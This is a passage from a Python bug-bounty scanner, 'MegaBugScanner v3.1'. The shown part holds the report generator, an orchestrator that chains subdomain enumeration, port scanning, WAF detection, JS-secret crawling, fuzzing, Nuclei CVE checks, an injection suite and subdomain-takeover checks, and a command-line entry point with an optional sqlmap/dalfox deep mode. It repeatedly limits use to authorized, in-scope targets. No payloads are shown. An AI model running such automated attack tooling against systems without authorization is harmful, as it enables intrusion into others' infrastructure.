<div class="stat"><b>{len(self.findings)}</b>Findings</div>
<div class="stat"><b>{len(self.subdomains)}</b>Subdomains</div>
<div class="stat"><b>{len(self.urls)}</b>URLs</div>
<div class="stat"><b>{len(self.ports)}</b>Ports</div></div>
<h2>🌐 Subdomains ({len(self.subdomains)})</h2><ul>{subs}</ul>
<h2>🔌 Ports ({len(self.ports)})</h2><ul>{ports}</ul>
<h2>⚠️ Findings ({len(self.findings)})</h2>
<table><tr><th>Severity</th><th>Category</th><th>URL</th><th>Detail</th></tr>{rows}</table>
<p style="margin-top:30px;color:#64748b">Generated by MegaBugScanner v3.1 - authorized testing only</p>
</body></html>"""
        open(f"{base}.html", "w").write(html)

        print(f"\n{G}[+] Reports saved:{X}")
        for ext in (".json", ".md", ".html", "_poc.txt"):
            print(f"    {C}->{X} {base}{ext}")

    # ============ ORCHESTRATOR ============
    def run(self):
        print(BANNER)
        print(f"{B}[*]{X} Target: {self.domain} | Threads: {self.threads} | Deep: {self.deep}")
        self.run_stage(1, "Subdomain Enum", self.stage_subdomains)
        self.run_stage(2, "Port Scan", self.stage_ports)
        self.run_stage(3, "HTTP Probe + Tech", self.stage_probe)
        self.run_stage(4, "WAF Detect", self.stage_waf)
        self.run_stage(5, "Crawl + JS Secrets", self.stage_crawl)
        self.run_stage(6, "Dir Fuzz + Interesting Files", self.stage_fuzz)
        self.run_stage(7, "Nuclei (CVEs + Takeover)", self.stage_nuclei)
        self.run_stage(8, "Injection Suite", self.stage_injection)
        self.run_stage(9, "Subdomain Takeover", self.stage_takeover)

        print(f"\n{BOLD}{M}{'='*60}{X}")
        counts = {}
        for f_ in self.findings:
            counts[f_["severity"]] = counts.get(f_["severity"], 0) + 1
        for s in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"):
            if s in counts:
                col = {"CRITICAL": R, "HIGH": R, "MEDIUM": Y, "LOW": B, "INFO": C}[s]
                print(f"  {col}{s}: {counts[s]}{X}")
        print(f"{'='*60}{X}")
        self.run_stage(10, "Report Generation", self.generate_report)

# ================= MAIN =================
def main():
    ap = argparse.ArgumentParser(description="MegaBugScanner v3.1 - All-in-One (Auto Setup + Scan + Report)")
    ap.add_argument("--setup", action="store_true", help="Sirf tools install karo (Kali/Linux)")
    ap.add_argument("-d", "--domain", help="Target domain (in-scope only)")
    ap.add_argument("-t", "--threads", type=int, default=20)
    ap.add_argument("-c", "--collaborator", help="Interactsh/callback URL for SSRF detection")
    ap.add_argument("-o", "--output", default="output")
    ap.add_argument("--deep", action="store_true", help="Deep mode - sqlmap/dalfox auto-run (slow)")
    ap.add_argument("--no-nuclei", action="store_true", help="Nuclei stage skip karo")
    ap.add_argument("-s", "--silent", action="store_true")
    args = ap.parse_args()

    print(f"{Y}[!] Authorized testing only - in-scope HackerOne targets.{X}")

    if args.setup:
        setup_tools()
        sys.exit(0)

    if not args.domain:
        ap.print_help()
        sys.exit(1)

    ensure_tools()   # Kali pe missing tools auto-install
    MegaScanner(args.domain, args.threads, args.collaborator, args.output,
                args.deep, args.no_nuclei, args.silent).run()

if __name__ == "__main__":
    main()